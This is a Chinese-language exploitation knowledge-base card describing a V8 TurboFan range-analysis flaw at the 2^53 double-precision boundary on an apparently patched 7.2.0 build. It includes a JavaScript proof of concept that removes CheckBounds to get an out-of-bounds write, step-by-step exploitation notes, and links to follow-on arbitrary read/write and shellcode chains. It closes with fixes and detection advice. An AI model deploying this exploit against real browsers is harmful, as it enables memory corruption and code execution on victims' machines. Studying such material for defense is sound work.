---
id: binary-pwn-browser-v8-range-double-precision-max-safe-integer-checkbounds-oob
title: V8 TurboFan max safe integer 边界 Range 失配：SpeculativeNumberAdd 类型上界被 double 舍入低估在 2^53，减法归零再乘 3 加 2 放大真实范围后 CheckBounds 被删致 JS 数组越界写
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-range-double-precision-boundary-speculative-number-add-checkbounds-elimination-oob
tags:
- binary
- pwn
- browser
- v8
- turbofan
- typer
- range-analysis
- checkbounds
- oob
- jit
- double-precision
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T23:07:28+08:00'
  notes: 已对照原文核对：MAX_SAFE_INTEGER 示例、PoC 的 x 三元表达式与 +=1/+=1/-=9007199254740991/*=3/+=2 及 Typer Range 注释（9007199254740990..9007199254740992、9007199254740991..9007199254740992、Range(0,1)、Range(0,3)、Range(2,5)）、解释/编译对照 (0,1)/(0,3)、(0,3)/(0,9)、(2,5)/(2,11)、SimplifiedLowering 删 CheckBounds 判定、2.1729236899484e-311=(1024).smi2f() 均与原文一致。补丁源码原文未贴出，卡内已注明编译路径为精确整数和为据推断。未复现
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-range-double-precision-max-safe-integer-checkbounds-oob/
draft: false
kb_aliases:
- max safe integer range 失配
- 9007199254740992 + 1 舍入回自身
- SpeculativeNumberAdd Range 上界低估
- SimplifiedLowering 删除 CheckBounds
- range analysis 与编译后实际 range 不一致
- 减法归零再乘 3 加 2 放大越界下标
---

## 一句话结论

在打有加法规约（addition reducer）补丁的 V8 7.2.0 d8 上，TurboFan Typer 用 double 运算推 `SpeculativeNumberAdd` 的类型上界停在 9007199254740992（`9007199254740992 + 1` 在 IEEE-754 里舍入回自身），而编译后的实际加法结果是精确整数、可到 9007199254740994；用 `x -= 9007199254740991` 把差值归到 0 附近（类型说 Range(0,1)、编译后实际 (0,3)）再 `x *= 3; x += 2` 放大后，最终索引类型是 Range(2,5) 而真实取值为 11，长度 6 的 `a` 在 SimplifiedLowering 里满足 `index_type.Max() < length_type.Min()`（5<6）被删掉 CheckBounds，`a[x]` 成为越界写。

## 原理

- **浮点精度边界**：`Number.MAX_SAFE_INTEGER = 2^53 - 1 = 9007199254740991`；double 在 2^53 以上只能表示偶数，`9007199254740992 + 1` 舍入回 `9007199254740992`（round-to-even），`9007199254740992 + 2` 才是 `9007199254740994`。
- **PoC 的索引形状**：`x = doit ? 9007199254740992 : 9007199254740991 - 2`（两分支常数 9007199254740992 / 9007199254740989 在 IR 里合并成 Phi）。随后两次 `x += 1`、一次 `x -= 9007199254740991`、`x *= 3`、`x += 2`。
- **Typer 的 Range（按 double 语义算边界）**：第一次加后 `Range(9007199254740990, 9007199254740992)`（上界 9007199254740992+1 舍入回 9007199254740992）；第二次加后 `Range(9007199254740991, 9007199254740992)`；减后 `Range(0, 1)`；乘 3 后 `Range(0, 3)`；加 2 后 `Range(2, 5)`。
- **编译后实际范围**：原文注释给出「解释 vs 编译」的对照——减后 `解释: range(0,1); 编译: (0,3)`，乘 3 后 `(0,3) / (0,9)`，加 2 后 `(2,5) / (2,11)`。也就是说编译路径的加法没有在 2^53 处被 double 舍入吃掉：`9007199254740992 + 1 + 1 = 9007199254740994`（精确整数），减 9007199254740991 得 3，乘 3 得 9，加 2 得 11；而解释执行走 IEEE-754 double 得 (0,1)→(0,3)→(2,5)。（补丁 `addition-reducer.patch` 的源码原文未贴出；从 IR 类型注释与「解释/编译」数值差可推知：编译路径按精确整数和计算，Typer 仍用 double 舍入算边界。）
- **为什么能删 CheckBounds**：SimplifiedLowering 中 `if (index_type.IsNone() || length_type.IsNone() || (index_type.Min() >= 0.0 && index_type.Max() < length_type.Min()))` 满足即认为边界检查冗余。这里 `index_type` 是 `Range(2,5)`，`length_type` 是 `Range(6,6)`（`a` 长度 6），`5 < 6` 成立，CheckBounds 被移除。
- **越界如何成立**：运行时走 `doit=true` 分支的编译结果 x = 11，`a[x]` 直接访问 `a` 的 elements 数据区第 11 个 8 字节槽；`a` 只有 6 个元素，第 11 槽落到相邻数组的 elements 头（如 b 的 FixedDoubleArray length 槽）上，写值 `2.1729236899484e-311`（位模式 0x0000040000000000，即 Smi 1024 的编码）就把 b 的 elements length 改成 1024。
- **本质**：范围推断（Typer）与 lowering 后实际运算语义不一致时，边界检查基于错误类型被删除；用「先减基准把差异归零 + 再乘/加放大」可以把 2 的误差搬进 `[0, length)` 并在长度 6 的数组上放大成 11 的越界下标。

## 触发条件

- 目标 V8 为打了 addition reducer 补丁的 7.2.0 candidate 构建（`patch -p1 < ./addition-reducer.patch` 后编译 d8；未打补丁的官方 V8 不成立）。原文只写测试环境为 `V8 version 7.2.0 (candidate)`，未声明受影响版本区间。
- 被优化函数含三元表达式产生两个常数的 Phi（`doit ? 9007199254740992 : 9007199254740991 - 2`），并依次做 `+=1`、`+=1`、`-=9007199254740991`、`*=3`、`+=2`。
- 函数被 TurboFan 热化（如外层 `for (i<100000) foo(true)`），数组 `a` 长度 6，长度类型可被推为 `Range(6,6)`。
- 实际越界路径取 `doit=true`（x 编译值 11）；调用方即使始终传 true，参数类型仍按 Boolean 而非字面常量处理，Phi 保留。

## 利用步骤

1. 写 `foo(doit)`：`let a = [1.1, 1.2, 1.3, 1.4, 1.5, 1.6]; let x = doit ? 9007199254740992 : 9007199254740991 - 2;` 后接两次 `x += 1`、`x -= 9007199254740991`、`x *= 3`、`x += 2`。
2. 外层循环调用 `foo(true)` 十万次触发优化；优化前解释执行的真实 x 为 5（未越界），优化后编译值为 11。
3. 优化完成后 `a[x]` 的 CheckBounds 已被删，`a[11] = 2.1729236899484e-311` 越界写到 a.elements 之后第 5 个槽（a 第 6 个元素之后），命中相邻数组的 elements length 槽。
4. 用外部循环/副作用判断越界已生效（如原越界下标 `g2[12]` 不再为 undefined 后 break），再继续后续相对 OOB 原语。

## PoC

```javascript
function foo(doit) {
    let a = [1.1, 1.2, 1.3, 1.4, 1.5, 1.6];
    let x = doit ? 9007199254740992 : 9007199254740991 - 2;
    x += 1;                 // Typer #30 Type: Range(9007199254740990, 9007199254740992)
    x += 1;                 // Typer #31 Type: Range(9007199254740991, 9007199254740992)
    x -= 9007199254740991;  // Typer #33 Type: Range(0, 1)；解释 (0,1) / 编译 (0,3)
    x *= 3;                 // Typer #35 Type: Range(0, 3)；解释 (0,3) / 编译 (0,9)
    x += 2;                 // Typer #37 Type: Range(2, 5)；解释 (2,5) / 编译 (2,11)
    a[x] = 2.1729236899484e-311;  // CheckBounds 被删；编译值 x=11 越界写，(1024).smi2f()
}
for (var i = 0; i < 100000; i++) { foo(true); }
```

删除边界检查的判定（原文 SimplifiedLowering 片段）：

```
if (index_type.IsNone() || length_type.IsNone() ||
    (index_type.Min() >= 0.0 && index_type.Max() < length_type.Min()))
// index_type: Range(2, 5)；length_type: Range(6, 6) → 5 < 6 成立 → 移除 CheckBounds
```

`2.1729236899484e-311` 的 double 位模式为 `0x0000040000000000`，即 Smi `1024 << 32` 的编码（把相邻数组 elements length 改为 1024）。

## 变体与关联

- **同类 CheckBounds 消除**：[[binary-pwn-browser-v8-reduceint32add-2plus2eq5-typer-hardening-oob]]（2+2=>5 错误常量折叠）、[[binary-pwn-browser-v8-math-expm1-minuszero-type-checkbounds-oob]]（Math.expm1 类型漏 -0）、[[binary-pwn-browser-v8-cve-2019-5782-arguments-length-shift-range-checkbounds-oob-arraybuffer-vtable-rop]]（arguments.length 经 ArgumentsLength 重算 Range(0,0)）、[[binary-pwn-browser-v8-escape-analysis-mergefields-phi-type-checkbounds-oob]]（Phi 类型陈旧）、[[binary-pwn-browser-v8-turbofan-uint32lessthan-plus1-checkbounds-off-by-one]]（Uint32LessThan 折叠被改 +1）。
- **后续衔接**：本卡只到「CheckBounds 被删 → 短距 OOB 写」；用 Smi 1024 改相邻 double 数组 elements length 得相对 OOB（该步骤与 [[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]] 同型，未另建卡）、on-heap Float64Array backing store 任意读写见 [[binary-pwn-browser-v8-onheap-float64array-backingstore-base-pointer-arb-rw]]，Chrome 地址泄露链见 [[binary-pwn-browser-v8-chrome-builtin-trampoline-cxa-finalize-got-libc-environ-leak]]，栈 ROP 见 [[binary-pwn-browser-v8-retn-sled-stack-rop-mprotect-shellcode]]。
- **放大技巧**：`x -= C` 把真实范围与类型范围的差平移到 0 附近（小整数），`*3` 把差值线性放大，`+2` 平移；只要最终 `index_type.Max() < length` 而真实值 ≥ length 即越界。
- **边界**：依赖带补丁的 V8（未打补丁时编译后范围与解释一致、无越界）；语义分叉点是 2^53 的 double 舍入（原文注释数值为据）；其它版本是否同样表现需按补丁实现确认。

## 检测与防御

- **修复**：让 Typer 的 Range 运算与实际 lowering 运算语义一致（若编译后按精确整数加，类型推断也要按精确整数算；或在接近 `Number.MAX_SAFE_INTEGER` 时放弃收敛、放宽为 Number），避免类型撒谎。
- **加固**：保留 CheckBounds 的真实运行时检查（不因静态 Range 推断删除）；启用 V8 的 typer hardening / checkbounds hardening 相关选项，降低类型误判被利用的概率。
- **检测**：JS 中在 `Number.MAX_SAFE_INTEGER` 附近做加减再乘加放大的循环；`--trace-turbo`/`%DebugPrint` 出现 Range 类型与运行时不符、CheckBounds 被移除；相邻数组的 elements length 异常改变。
